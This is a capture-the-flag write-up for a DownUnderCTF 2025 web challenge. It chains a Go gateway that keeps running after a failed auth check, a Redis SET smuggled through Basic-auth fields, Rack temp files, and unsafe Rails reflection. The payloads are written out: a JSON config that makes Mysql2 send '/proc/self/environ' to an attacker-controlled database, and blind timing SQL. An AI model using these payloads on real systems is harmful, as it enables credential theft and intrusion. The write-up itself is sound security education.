# off dah rails m8: a gateway that kept going

*DownUnderCTF 2025 · web · 5 solves*

The name is accurate. This challenge starts with an API gateway that should reject bad credentials, continues through Redis and Rails, and ends with a blind database read. At every boundary, a small assumption is wrong: reporting an authentication failure is not the same as stopping; parsing a multipart upload before routing it is still a file write; and reflection over a JSON file is not harmless merely because the response is JSON.

> **Idea:** turn a failed Basic-auth request into a Redis `SET`, use the forged token to reach unsafe Rails reflection, make `Mysql2::Client` exfiltrate the Rails process environment, then use the leaked read-only database account as a timing oracle.

## The request that was rejected—and still ran

The Go gateway checks a Basic-auth token stored in Redis:

```go
ar, err := ValidateAuthToken(req)
if err != nil || !ar {
    http.Error(w, "invalid authentication token", http.StatusUnauthorized)
}
// execution continues
```

That missing `return` is the first opening. The gateway has already written a 401 to its client, but it still builds a new URL and sends the request onward.

It does so by interpolating raw Basic-auth fields into the URL:

```go
ba = u + ":" + p + "@"
return fmt.Sprintf("http://%s%s%s", ba, req.Host, req.URL.RequestURI()), nil
```

Then a regex is meant to rewrite every destination to Rails:

```go
regexp.MustCompile(`^(https?://)(.*)(/.*)$`)
```

A newline in the URL fragment is the hinge. Go permits it there, while `.` does not cross it in this regular expression. With the external request method changed to `SET`, the decoded Basic credential is:

```text
mr:fatmonke@127.0.0.1:6379/hacker-user#\n
```

The proxy's outbound request reaches Redis instead of Rails. Redis interprets its request line as:

```text
SET /hacker-user HTTP/1.1
```

That installs a usable Basic-auth credential: username `/hacker-user`, password `HTTP/1.1`. A 401 response to the original request changes none of this; the side effect has already happened.

## Turning Rack's temp file into a configuration file

After authentication, the Rails app accepts a filename through the request and reflects the named class:

```ruby
config_hash = JSON.load_file(params[:config])
config_hash["type"].constantize.new(config_hash["arg"])
```

I still needed to put JSON at a pathname readable by the Puma worker. `POST /upload` is not a valid route, but Rack parses the multipart body before it produces the routing error. The uploaded JSON therefore briefly exists as an unlinked `RackMultipart...` temporary file, still reachable by the worker as `/proc/self/fd/<n>`.

The object worth instantiating is `Mysql2::Client`. Its `local_infile` option makes `LOAD DATA LOCAL INFILE` a client-side file transfer: the database server asks for a pathname and the Rails-side MySQL client sends the contents. Pointing that client at a MariaDB collector under my control leaks the Rails process environment:

```json
{
  "type": "Mysql2::Client",
  "arg": {
    "host": "collector",
    "username": "exfil",
    "password": "exfil-pass",
    "database": "exfil",
    "local_infile": true,
    "init_command": "LOAD DATA LOCAL INFILE '/proc/self/environ' INTO TABLE leaks"
  }
}
```

That yields `DB_USER` and `DB_PASSWORD`. The account has `SELECT` on the flag table, but the controller does not return query results, so the final step is deliberately blind.

## Reading two hex digits at a time

Rather than make up to 160 prefix guesses, the solver turns each two-character hexadecimal chunk into a delay:

```sql
SELECT SLEEP(
  CAST(CONV(SUBSTRING(flag, 7, 2), 16, 10) AS UNSIGNED) * 0.04
) FROM flag;
```

`6f` becomes decimal 111, which adds about 4.44 seconds. A zero-delay control request establishes the normal application overhead; five delayed requests recover the ten hexadecimal characters after `DUCTF{`.

The awkward operational detail is file-descriptor lifetime. My first version assumed the next Rack tempfile would have the next numerical FD. The gateway's connection handling made that false. The final solver only moves forward from the last successful descriptor and uploads the timing configurations in one multipart body, where their descriptors are consecutive. It also starts at the known-safe tempfile range instead of poking arbitrary low descriptors—some of those are pipes, and blocking one can stall a worker.

```mermaid
flowchart LR
    A[Unauthenticated Go request] --> B[Redis SET creates Basic token]
    B --> C[Multipart upload becomes /proc/self/fd/N]
    C --> D[Mysql2 reflection]
    D --> E[LOCAL INFILE leaks DB credentials]
    E --> F[Timing queries recover flag]
```

[`solve.py`](solve.py) automates the complete chain. It uses a raw socket for the deliberate HTTP/Redis crossover, then ordinary HTTP only after a real Basic token exists.

## Reproduction notes

The organizer-published [challenge source](https://github.com/DownUnderCTF/Challenges_2025_Public/tree/main/web/off_dah_rails_m8) includes the static event configuration, while the downloadable [`off-dah-rails-m8.zip`](off-dah-rails-m8.zip) contains a placeholder `FAKE{...}` value in its embedded compose file. The screenshot below comes from the public source configuration, explicitly supplied to a local container; it is not a claim that the handout ZIP itself contains the event flag.

One reproducible local layout is a challenge container and an attacker-controlled MariaDB instance on the same Docker network:

```sh
unzip off-dah-rails-m8.zip -d /tmp/off-dah-rails
docker build -t ductf2025-off-dah-rails-local /tmp/off-dah-rails/off-dah-rails-m8
docker network create ductf-odr-net

docker run -d --rm --name ductf-odr-collector --network ductf-odr-net \
  --network-alias collector -p 33306:3306 \
  -e MARIADB_ROOT_PASSWORD=collector-root \
  -e MARIADB_DATABASE=exfil -e MARIADB_USER=exfil -e MARIADB_PASSWORD=exfil-pass \
  mariadb:10.11 --local-infile=1
mysql -h 127.0.0.1 -P 33306 -u exfil -pexfil-pass exfil \
  -e 'CREATE TABLE leaks (data LONGBLOB);'

docker run -d --rm --name ductf-odr-target --network ductf-odr-net -p 31349:1337 \
  -e ADMIN_TOKEN=2973c412991451d5c1b9741a22444007e73c3d1412f92a654d23ffadd63ccc45 \
  -e FLAG='DUCTF{6f1409b9f6}' \
  -e DB_USER=thefatcontroller \
  -e DB_PASSWORD=de13c3cc60e134ff099875230ebfb9e6480635d273a1fea9d6b31f5766b75f59 \
  ductf2025-off-dah-rails-local
```

Then run:

```sh
python3 -m pip install requests PyMySQL
python3 solve.py --host 127.0.0.1 --port 31349 --first-fd 13
```

The local capture shows the five timing measurements arriving as five two-digit chunks:

![Local solver output, including the recovered suffix.](images/local-solver-run.png)

The lasting lesson is less exotic than the payload: authorization failures must halt execution; credentials must be encoded before becoming URL components; and constructors selected from request data are deserialization sinks in all but name.
